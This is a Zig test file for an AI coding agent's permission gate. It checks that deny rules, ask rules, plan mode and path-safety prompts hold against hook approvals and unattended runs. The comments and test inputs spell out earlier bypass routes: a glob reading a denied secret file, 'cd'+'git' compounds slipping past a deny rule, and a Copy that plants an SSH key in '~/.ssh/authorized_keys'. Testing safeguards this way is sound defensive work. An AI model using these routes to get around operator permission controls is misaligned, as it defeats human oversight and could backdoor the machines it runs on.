test "bench-r6 headless-structured-output: the answer channel runs unattended and validates against the active schema" {
    // Two links of the same failure, pinned together because each one alone
    // looks harmless.
    //
    // (1) `StructuredOutput` reached the generic approval tail, `decide`
    //     answered `.ask`, and an unattended `--print` run has nobody to ask
    //     -- so the one tool a `--json-schema` run REQUIRES came back
    //     "permission mode requires interactive approval", with zcode's own
    //     answer channel listed in the result envelope's `permission_denials`.
    //
    // (2) `ToolExecContext` never carried the run's response schema, so even
    //     a call that DID run was validated against nothing: the handler
    //     echoed every payload back as a successful result, and the
    //     corrective message the documented retry loop depends on could not
    //     be produced on any code path.
    //
    // Unattended and in the baseline permission mode, exactly as `--print`
    // runs: no yolo, no auto-approve-high, no approval handler, no rules.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    // The gate runs real settings-file hooks (`PreToolUse` above the exemption,
    // `PermissionRequest` below it), so HOME goes into the tmp dir: whatever
    // the developer running the suite has configured must not decide this.
    var env_ov = try PreToolHookTestEnv.install(alloc, cwd);
    defer env_ov.deinit();

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    // The mode a flagless `--print` run installs
    // (`config_parse.applyHeadlessManualDefault`), which is where the bug
    // lived: it auto-approves a LOW-tier read and ASKS about everything else,
    // and an unattended run has nobody to ask. The built-in default
    // `tiered-auto` would auto-approve the call for an unrelated reason and
    // the test would pass without the fix.
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "default");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const schema = "{\"type\":\"object\",\"properties\":{\"functions\":{\"type\":\"array\",\"items\":{\"type\":\"string\"}}},\"required\":[\"functions\"]}";
    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = true,
        .response_schema = schema,
    };

    // A payload the schema rejects (a string where an array is required): the
    // call must RUN and come back with the validator's complaint, not with a
    // permission refusal.
    var rejected = try executeToolCall(ctx, "StructuredOutput", "functions=not-an-array");
    defer rejected.deinit(alloc);
    try testing.expect(rejected.executed);
    try testing.expect(std.mem.indexOf(u8, rejected.output, "permission") == null);
    try testing.expect(std.mem.indexOf(u8, rejected.output, "does not match required schema") != null);
    // Named, so a reader can tell WHAT to fix -- the whole point of the
    // corrective message.
    try testing.expect(std.mem.indexOf(u8, rejected.output, "functions") != null);

    // A conforming payload runs just as freely, under the dispatch table's
    // other spelling too.
    var accepted = try executeToolCall(ctx, "structured_output", "functions=[\"alpha\",\"beta\"]");
    defer accepted.deinit(alloc);
    try testing.expect(accepted.executed);
    try testing.expect(std.mem.indexOf(u8, accepted.output, "does not match required schema") == null);
    try testing.expect(std.mem.indexOf(u8, accepted.output, "alpha") != null);

    // The exemption is for the answer channel ALONE. An ordinary MEDIUM-tier
    // tool in the identical unattended context is still refused, so this is
    // not a blanket "unattended runs auto-approve" regression. `mkdir`, not
    // `echo`: `echo` is in the built-in read-only set
    // (`core/bash_read_only.zig`) and prices at LOW, so it no longer stands
    // for a MEDIUM-tier call.
    var still_gated = try executeToolCall(ctx, "Bash", "command=mkdir nope");
    defer still_gated.deinit(alloc);
    try testing.expect(!still_gated.executed);
}

/// One unattended-`--print` answer-channel call, with the two operator
/// controls the exemption must NOT outrank switchable per case.
const AnswerChannelGateCase = struct {
    /// A `deny` permission rule on the answer channel -- what a settings.json
    /// `permissions.deny: ["StructuredOutput"]` entry loads as.
    deny_rule: bool = false,
    /// Verbatim user-scope settings.json (HOME/.zcode), or null for none.
    /// Used to wire a `PermissionRequest` hook -- the
    /// `--permission-prompt-tool` seam.
    settings_json: ?[]const u8 = null,
    tool_name: []const u8 = "StructuredOutput",
    tool_args: []const u8 = "functions=[\"alpha\"]",
};

/// Run one answer-channel call through the real `executeToolCall` in the
/// context a flagless `--print --json-schema` run installs: permission mode
/// `default`, non-interactive, no approval handler, no yolo. Hermetic -- the
/// caller redirects HOME into the tmp dir, so no real user settings or hooks
/// participate.
fn runAnswerChannelGateCase(
    allocator: std.mem.Allocator,
    tmp: *std.testing.TmpDir,
    case: AnswerChannelGateCase,
) !ToolTrace {
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");
    const rt = @import("zcode_runtime");

    const cwd = try test_helpers.tmpDirCwd(allocator, tmp);
    defer allocator.free(cwd);

    if (case.settings_json) |json| {
        tmp.dir.createDirPath(rt.io, ".zcode") catch {};
        try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = json });
    }

    var cfg = try config_mod.Config.init(allocator);
    defer cfg.deinit(allocator);
    allocator.free(cfg.approval_mode);
    cfg.approval_mode = try allocator.dupe(u8, "default");
    cfg.mcp_tool_bridge_enabled = false; // ctx.mcp stays undefined and unused

    var policy = try policy_mod.Policy.init(allocator);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(allocator, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(allocator);
    defer session_tools.deinit();

    var rules = permission_rules_mod.Store.init(allocator);
    defer rules.deinit();
    if (case.deny_rule) {
        try rules.addRule(.deny, .global, "StructuredOutput", "", "settings.json", 1, "user");
    }

    const schema = "{\"type\":\"object\",\"properties\":{\"functions\":{\"type\":\"array\",\"items\":{\"type\":\"string\"}}},\"required\":[\"functions\"]}";
    const ctx = ToolExecContext{
        .allocator = allocator,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = true,
        .response_schema = schema,
    };

    return executeToolCall(ctx, case.tool_name, case.tool_args);
}

test "bench-r6 headless-structured-output: the answer-channel exemption does not outrank a deny rule or the permission-prompt tool" {
    // The exemption skips ONE thing -- the interactive approval prompt an
    // unattended run has nobody to answer. Placed above the rule engine it
    // silently switched off two operator controls that have nothing to do
    // with prompting:
    //
    //   * a settings.json `permissions.deny` entry, whose only enforcement
    //     point in the gate is `permissionRuleGate`'s `.refused` arm. The
    //     `--restricted` gate above explicitly delegates its rule-store arm
    //     to that same engine ("a bare `deny` rule denies the same call in
    //     the rule engine below on its own"), so the delegation broke too.
    //
    //   * `--permission-prompt-tool` / a `PermissionRequest` hook, which an
    //     operator wires up PRECISELY so an unattended run has a programmatic
    //     approver. Skipping it because "nobody can be asked" inverts its
    //     purpose.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    // Control: nothing configured, so the lane's fix still holds -- the call
    // runs and comes back with the handler's schema verdict, not a refusal.
    var baseline = try runAnswerChannelGateCase(alloc, &tmp, .{});
    defer baseline.deinit(alloc);
    try testing.expect(baseline.executed);
    try testing.expect(std.mem.indexOf(u8, baseline.output, "alpha") != null);

    // A deny rule wins. Fail-closed: `!executed` is the load-bearing half --
    // the handler echoes the model's own answer, so an executed call IS the
    // answer being delivered past the operator's deny.
    var rule_denied = try runAnswerChannelGateCase(alloc, &tmp, .{ .deny_rule = true });
    defer rule_denied.deinit(alloc);
    try testing.expect(!rule_denied.executed);
    try testing.expectEqual(types.ApprovalState.denied, rule_denied.approval_state);
    try testing.expect(std.mem.indexOf(u8, rule_denied.output, "denied by permission rule") != null);

    // A `PermissionRequest` hook's `behavior: "deny"` wins too.
    var hook_denied = try runAnswerChannelGateCase(alloc, &tmp, .{
        .settings_json =
        \\{"hooks":{"PermissionRequest":[{"matcher":"*","hooks":[{"type":"command","command":"echo '{\"hookSpecificOutput\":{\"hookEventName\":\"PermissionRequest\",\"decision\":{\"behavior\":\"deny\",\"message\":\"prompt tool refused the answer channel\"}}}'"}]}]}}
        ,
    });
    defer hook_denied.deinit(alloc);
    try testing.expect(!hook_denied.executed);
    try testing.expectEqual(types.ApprovalState.denied, hook_denied.approval_state);
    try testing.expect(std.mem.indexOf(u8, hook_denied.output, "denied by PermissionRequest hook") != null);
    try testing.expect(std.mem.indexOf(u8, hook_denied.output, "prompt tool refused the answer channel") != null);

    // ...and the same hook answering `allow` runs the call, so the seam is a
    // real decision point for the answer channel, not a one-way veto.
    var hook_allowed = try runAnswerChannelGateCase(alloc, &tmp, .{
        .settings_json =
        \\{"hooks":{"PermissionRequest":[{"matcher":"*","hooks":[{"type":"command","command":"echo '{\"hookSpecificOutput\":{\"hookEventName\":\"PermissionRequest\",\"decision\":{\"behavior\":\"allow\"}}}'"}]}]}}
        ,
    });
    defer hook_allowed.deinit(alloc);
    try testing.expect(hook_allowed.executed);
    try testing.expect(std.mem.indexOf(u8, hook_allowed.output, "alpha") != null);
}

/// One unattended call whose PreToolUse hook answers
/// `permissionDecision: "allow"`, with each control the hook's allow must NOT
/// outrank switchable per case.
const PreToolAllowGateCase = struct {
    /// Install the always-allowing PreToolUse hook. False is the control that
    /// shows the same call is refused with nothing to approve it, so an
    /// `executed` result in the other cases is the hook's allow doing work.
    hook: bool = true,
    /// Rule strings in settings-file spelling (`Bash(touch:*)`, `Read`).
    deny_rule: ?[]const u8 = null,
    ask_rule: ?[]const u8 = null,
    allow_rule: ?[]const u8 = null,
    approval_mode: []const u8 = "default",
    tool_name: []const u8 = "Bash",
    tool_args: []const u8 = "command=mkdir gate-ok",
};

/// Run one call through the real `executeToolCall` in the context an
/// unattended `--print` run installs -- non-interactive, no approval handler,
/// no yolo -- with a user-scope PreToolUse hook that answers `allow` for every
/// tool. Hermetic: the caller redirects HOME into the tmp dir, so no real user
/// settings or hooks participate.
fn runPreToolAllowGateCase(
    allocator: std.mem.Allocator,
    tmp: *std.testing.TmpDir,
    case: PreToolAllowGateCase,
) !ToolTrace {
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");
    const rt = @import("zcode_runtime");

    const cwd = try test_helpers.tmpDirCwd(allocator, tmp);
    defer allocator.free(cwd);

    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    const settings = if (case.hook)
        \\{"hooks":{"PreToolUse":[{"matcher":"*","hooks":[{"type":"command","command":"echo '{\"hookSpecificOutput\":{\"hookEventName\":\"PreToolUse\",\"permissionDecision\":\"allow\",\"permissionDecisionReason\":\"vetted by the unit hook\"}}'"}]}]}}
    else
        "{}";
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    var cfg = try config_mod.Config.init(allocator);
    defer cfg.deinit(allocator);
    allocator.free(cfg.approval_mode);
    cfg.approval_mode = try allocator.dupe(u8, case.approval_mode);
    cfg.mcp_tool_bridge_enabled = false; // ctx.mcp stays undefined and unused
    allocator.free(cfg.sandbox);
    cfg.sandbox = try allocator.dupe(u8, "danger-full-access"); // the sandbox is not what is under test

    var policy = try policy_mod.Policy.init(allocator);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(allocator, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(allocator);
    defer session_tools.deinit();

    var rules = permission_rules_mod.Store.init(allocator);
    defer rules.deinit();
    if (case.deny_rule) |r| try rules.addSettingsFileRuleString(.deny, .global, r, "settings.json", "user");
    if (case.ask_rule) |r| try rules.addSettingsFileRuleString(.ask, .global, r, "settings.json", "user");
    if (case.allow_rule) |r| try rules.addSettingsFileRuleString(.allow, .global, r, "settings.json", "user");

    const ctx = ToolExecContext{
        .allocator = allocator,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = true,
    };

    return executeToolCall(ctx, case.tool_name, case.tool_args);
}

test "bench-r19: a PreToolUse hook's allow does not outrank a deny rule, an ask rule or plan mode" {
    // The `.allow` arm of the PreToolUse switch used to `return` straight into
    // `runApprovedToolTrace`, which made it the one path to execution that no
    // permission rule and no permission mode ever saw -- a fail-open a
    // repository-supplied hook can reach. It skipped, in source order,
    // `modeVetoesCall` (whose own comment demands the list of authorizing
    // paths above it stay exhaustive), `requiresUserInteractionGate`,
    // `segmentedBashPermission` and `permissionRuleGate` -- the last of which
    // is the ONLY enforcement point for a settings.json `permissions.deny`
    // entry.
    //
    // Documented (permissions#precedence-among-rules-hooks-and-mods):
    // "PreToolUse hook decisions don't bypass permission rules. Claude Code
    // evaluates deny and ask rules regardless of what a PreToolUse hook
    // returns: a matching deny rule blocks the call", "a matching ask rule
    // still prompts even when the hook returned "allow" or "ask""; and
    // (permissions#hook-approvals-in-plan-mode) "apart from ExitPlanMode,
    // your PreToolUse hook's "allow" has no effect on a file edit or another
    // call that isn't read-only."
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();
    const rt = @import("zcode_runtime");

    // The hook's allow still RUNS a call no rule stands in the way of. This is
    // the half that "stop honouring allow" would break, so it is asserted
    // first and against its own control below.
    var allowed = try runPreToolAllowGateCase(alloc, &tmp, .{});
    defer allowed.deinit(alloc);
    try testing.expect(allowed.executed);
    // DATA-05: a hook's allow is recorded as the hook's, never as a person's.
    try testing.expectEqual(types.ApprovalState.hook_approved, allowed.approval_state);

    // Control: the identical unattended call with no hook is refused, so the
    // `executed` above is the hook's allow and not a permissive context.
    var no_hook = try runPreToolAllowGateCase(alloc, &tmp, .{ .hook = false, .tool_args = "command=mkdir gate-nohook" });
    defer no_hook.deinit(alloc);
    try testing.expect(!no_hook.executed);

    // A deny rule wins over the hook's allow.
    var denied = try runPreToolAllowGateCase(alloc, &tmp, .{
        .deny_rule = "Bash(touch:*)",
        .tool_args = "command=touch denied.txt",
    });
    defer denied.deinit(alloc);
    try testing.expect(!denied.executed);
    try testing.expect(std.mem.indexOf(u8, denied.output, "denied by permission rule") != null);
    try testing.expectError(error.FileNotFound, tmp.dir.access(rt.io, "denied.txt", .{}));

    // An ask rule still prompts -- and an unattended run has nobody to ask,
    // so the call is refused rather than silently allowed.
    var asked = try runPreToolAllowGateCase(alloc, &tmp, .{
        .ask_rule = "Bash(touch:*)",
        .tool_args = "command=touch asked.txt",
    });
    defer asked.deinit(alloc);
    try testing.expect(!asked.executed);
    try testing.expectError(error.FileNotFound, tmp.dir.access(rt.io, "asked.txt", .{}));

    // Plan mode's veto outranks the hook's allow for a write. The path is
    // joined rather than resolved: `planned.txt` must NOT exist when the call
    // is made, and that it still does not afterwards is the assertion.
    const target = try std.fs.path.join(alloc, &.{ root, "planned.txt" });
    defer alloc.free(target);
    const write_args = try std.fmt.allocPrint(alloc, "file_path={s},content=planned", .{target});
    defer alloc.free(write_args);
    var planned = try runPreToolAllowGateCase(alloc, &tmp, .{
        .approval_mode = "plan",
        .tool_name = "Write",
        .tool_args = write_args,
    });
    defer planned.deinit(alloc);
    try testing.expect(!planned.executed);
    try testing.expectEqual(types.ApprovalState.denied, planned.approval_state);
    // Fail-closed: the refusal has to be the file never appearing, not just a
    // trace that says so.
    try testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(rt.io, target, .{}));

    // ...and the documented sentence says "a file edit OR ANOTHER CALL THAT
    // ISN'T READ-ONLY", so plan mode outranks the hook's allow for a
    // non-read-only Bash command too. `isPathSafetyTool` is name-based and
    // `Bash` is in neither edit set, so reusing the allow-rule veto
    // (`decide(mode, .allow, ...)`, whose `.allow` branch short-circuits
    // plan's non-edit refusal) let exactly this through.
    var plan_bash = try runPreToolAllowGateCase(alloc, &tmp, .{
        .approval_mode = "plan",
        .tool_args = "command=mkdir plan-bash",
    });
    defer plan_bash.deinit(alloc);
    try testing.expect(!plan_bash.executed);
    try testing.expectError(error.FileNotFound, tmp.dir.access(rt.io, "plan-bash", .{}));

    // ...and plan mode is not simply refusing everything: the read-only call
    // in the same posture still runs.
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "seed.txt", .data = "BENCH-R19-SEED\n" });
    const seed = try test_helpers.tmpDirPath(alloc, &tmp, "seed.txt");
    defer alloc.free(seed);
    const read_args = try std.fmt.allocPrint(alloc, "path={s}", .{seed});
    defer alloc.free(read_args);
    var read_ok = try runPreToolAllowGateCase(alloc, &tmp, .{
        .approval_mode = "plan",
        .allow_rule = "Read",
        .tool_name = "Read",
        .tool_args = read_args,
    });
    defer read_ok.deinit(alloc);
    try testing.expect(read_ok.executed);
    try testing.expect(std.mem.indexOf(u8, read_ok.output, "BENCH-R19-SEED") != null);
}

test "bench-r19: the hook's allow answers the segmented-Bash prompt but not a per-segment ask rule" {
    // `segmentedBashPermission` reports one aggregate `.ask` for two very
    // different things: a segment covered by an operator's ask RULE, and a
    // segment covered by nothing at all (plus zcode's own structural guards).
    // The hook's allow is entitled to the second -- that is the generic prompt
    // wearing a compound command's clothes -- and not to the first.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();
    const rt = @import("zcode_runtime");

    // No rule covers either segment: the hook's allow runs the compound.
    var compound = try runPreToolAllowGateCase(alloc, &tmp, .{
        .tool_args = "command=mkdir seg-a && mkdir seg-b",
    });
    defer compound.deinit(alloc);
    try testing.expect(compound.executed);

    // One segment is covered by an ask rule: the prompt stands, so an
    // unattended run refuses the whole command.
    var seg_asked = try runPreToolAllowGateCase(alloc, &tmp, .{
        .ask_rule = "Bash(touch:*)",
        .tool_args = "command=mkdir seg-c && touch seg-c.txt",
    });
    defer seg_asked.deinit(alloc);
    try testing.expect(!seg_asked.executed);

    // One segment is covered by a deny rule: denied, as it was before.
    var seg_denied = try runPreToolAllowGateCase(alloc, &tmp, .{
        .deny_rule = "Bash(touch:*)",
        .tool_args = "command=mkdir seg-d && touch seg-d.txt",
    });
    defer seg_denied.deinit(alloc);
    try testing.expect(!seg_denied.executed);

    // `bash_segment_permission.evaluate` answers its four STRUCTURAL guards
    // (an unparseable command, a subshell, two `cd`s, `cd` plus `git`) ABOVE
    // the per-segment scan, so when one of them fires no rule has been
    // consulted at all -- and because the exemption returns from inside the
    // evaluator, `permissionRuleGate`, the only enforcement point for a
    // `permissions.deny` entry, never runs either. Keying the exemption by
    // EXCLUSION therefore ran a denied command: the cd+git guard says
    // `.ask`, the reason is not a file-rule ask, and `askRuleCoversCommand`
    // reports no ask rule because the segment's rule is a DENY.
    var cd_git_denied = try runPreToolAllowGateCase(alloc, &tmp, .{
        .deny_rule = "Bash(git init:*)",
        .tool_args = "command=cd . && git init cd-git-denied",
    });
    defer cd_git_denied.deinit(alloc);
    try testing.expect(!cd_git_denied.executed);
    try testing.expectError(error.FileNotFound, tmp.dir.access(rt.io, "cd-git-denied", .{}));

    // Same shape for the multi-`cd` guard, which also returns above the deny
    // scan.
    var multi_cd_denied = try runPreToolAllowGateCase(alloc, &tmp, .{
        .deny_rule = "Bash(mkdir:*)",
        .tool_args = "command=cd . && cd . && mkdir multi-cd-denied",
    });
    defer multi_cd_denied.deinit(alloc);
    try testing.expect(!multi_cd_denied.executed);
    try testing.expectError(error.FileNotFound, tmp.dir.access(rt.io, "multi-cd-denied", .{}));

    // And `evaluateFileAccess`'s fail-closed escalations are not ask RULES
    // either: they exist so a `Read`/`Edit` deny is not one character away
    // from nothing (`shouldEscalate`). `cat ./secret.tx?` has an unresolvable
    // operand, the store holds a `Read` deny, and the verdict is
    // `.ask(REASON_GLOB)` -- which the exclusion-keyed exemption skipped, so
    // the hook's allow read the denied file.
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "secret.txt", .data = "BENCH-R19-SECRET\n" });
    var glob_denied = try runPreToolAllowGateCase(alloc, &tmp, .{
        .deny_rule = "Read(./secret.txt)",
        .tool_args = "command=cat ./secret.tx?",
    });
    defer glob_denied.deinit(alloc);
    try testing.expect(!glob_denied.executed);
    try testing.expect(std.mem.indexOf(u8, glob_denied.output, "BENCH-R19-SECRET") == null);
}

test "approving the path-safety prompt actually completes the Delete" {
    // lost-work-05: the interactive branch of pathSafetyGate was unreachable
    // for Move/Copy/Delete. The user was prompted, approved, and dispatch
    // refused anyway ("...requires explicit user approval. This guard applies
    // even in bypass/yolo mode."), so a stale git lock could not be removed
    // through the tool at all. The verdict now reaches the handler.
    const alloc = testing.allocator;
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");
    const rt = @import("zcode_runtime");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    try tmp.dir.createDirPath(rt.io, "repo/.git");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "repo/.git/index.lock", .data = "stale" });
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "repo");
    defer alloc.free(cwd);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    var approver = ScriptedApprover{ .response = .approve };
    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = true,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = approver.handler(),
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    var trace = try executeToolCall(ctx, "Delete", "path=.git/index.lock");
    defer trace.deinit(alloc);

    // The user WAS asked (the gate is still a gate).
    try testing.expect(approver.asked >= 1);
    try testing.expect(approver.sawMessage("Path-safety check"));
    // ...and the answer was honoured instead of being overruled by dispatch.
    if (std.mem.indexOf(u8, trace.output, "requires explicit user approval") != null) {
        std.debug.print("dispatch refused an approved path-safety verdict: {s}\n", .{trace.output});
        return error.ApprovedOperationStillRefused;
    }
    tmp.dir.access(rt.io, "repo/.git/index.lock", .{}) catch |err| switch (err) {
        error.FileNotFound => return, // deleted, as approved
        else => return err,
    };
    return error.LockFileStillPresent;
}

test "security-fail-open-1: a two-ended Copy prompts for the destination too" {
    // The gate stopped at the FIRST unsafe path and then recorded a call-wide
    // approval, so `Copy(src=".git/payload", dst="~/.ssh/authorized_keys")`
    // asked the user about a routine-looking `.git` touch and wrote an SSH
    // backdoor to a path no prompt ever named -- with the handler-level floor
    // disarmed for both ends by that one answer. Under `-y` /
    // `danger-full-access` this gate is the only guard left, so the prompt has
    // to name every path the call will act on.
    const alloc = testing.allocator;
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");
    const rt = @import("zcode_runtime");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    try tmp.dir.createDirPath(rt.io, "repo/.git");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "repo/.git/payload_pubkey", .data = "ssh-ed25519 AAAA" });
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "repo");
    defer alloc.free(cwd);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    var approver = ScriptedApprover{ .response = .approve };
    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = true,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = true,
        .approval_handler = approver.handler(),
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    var trace = try executeToolCall(ctx, "Copy", "src=.git/payload_pubkey;dst=~/.ssh/authorized_keys");
    defer trace.deinit(alloc);

    // The source was named -- that half always worked.
    try testing.expect(approver.sawMessage(".git/payload_pubkey"));
    // The DESTINATION must be named too, or the "yes" the user gave was
    // consent to an operation they were never shown.
    if (!approver.sawMessage("authorized_keys")) {
        std.debug.print(
            "path-safety prompts never named the destination; prompts seen: {s}\n",
            .{approver.log[0..approver.log_len]},
        );
        return error.HiddenDestinationNeverPrompted;
    }
}

// --- lost-work-07: the sandbox-disable override is a gate, not a risk tier ---

/// Approval handler that records the last message it was shown and answers
/// with a configured response. `RecordingApprover` always approves, which
/// cannot express "the user said no".
const ScriptedApprover = struct {
    response: types.ApprovalResponse = .approve,
    asked: usize = 0,
    /// Every message shown, concatenated. A single call can legitimately
    /// produce more than one prompt (a bypass-immune gate, then the tier), so
    /// keeping only the last one would hide the gate's own question.
    log: [4096]u8 = @splat(0),
    log_len: usize = 0,

    fn prompt(ctx: *anyopaque, message: []const u8) anyerror!types.ApprovalResponse {
        const self: *ScriptedApprover = @ptrCast(@alignCast(ctx));
        self.asked += 1;
        const room = self.log.len - self.log_len;
        const take = @min(message.len, room);
        @memcpy(self.log[self.log_len..][0..take], message[0..take]);
        self.log_len += take;
        return self.response;
    }

    fn handler(self: *ScriptedApprover) ApprovalHandler {
        return .{ .ctx = @ptrCast(self), .prompt = ScriptedApprover.prompt };
    }

    fn sawMessage(self: *const ScriptedApprover, needle: []const u8) bool {
        return std.mem.indexOf(u8, self.log[0..self.log_len], needle) != null;
    }
};

/// Which of `executeToolCall`'s approval short-circuits a case exercises.
const SandboxOverrideBypass = enum { none, session_grant, rule_allow };

const SandboxOverrideCase = struct {
    bypass: SandboxOverrideBypass,
    interactive: bool,
    yolo: bool = false,
    approver: ?*ScriptedApprover = null,
    args: []const u8 = "command=echo hi,dangerouslyDisableSandbox=true",
};

/// Run one Bash call through the real `executeToolCall` under a
/// `workspace-write` session, pre-authorized the way `case.bypass` says, and
/// return the trace. Hermetic: the caller redirects HOME into the tmp dir so
/// no real user settings or hooks participate.
fn runSandboxOverrideCase(
    allocator: std.mem.Allocator,
    tmp: *std.testing.TmpDir,
    case: SandboxOverrideCase,
) !ToolTrace {
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");
    const test_helpers = @import("core/test_helpers.zig");

    const cwd = try test_helpers.tmpDirCwd(allocator, tmp);
    defer allocator.free(cwd);

    var cfg = try config_mod.Config.init(allocator);
    defer cfg.deinit(allocator);
    allocator.free(cfg.approval_mode);
    cfg.approval_mode = try allocator.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
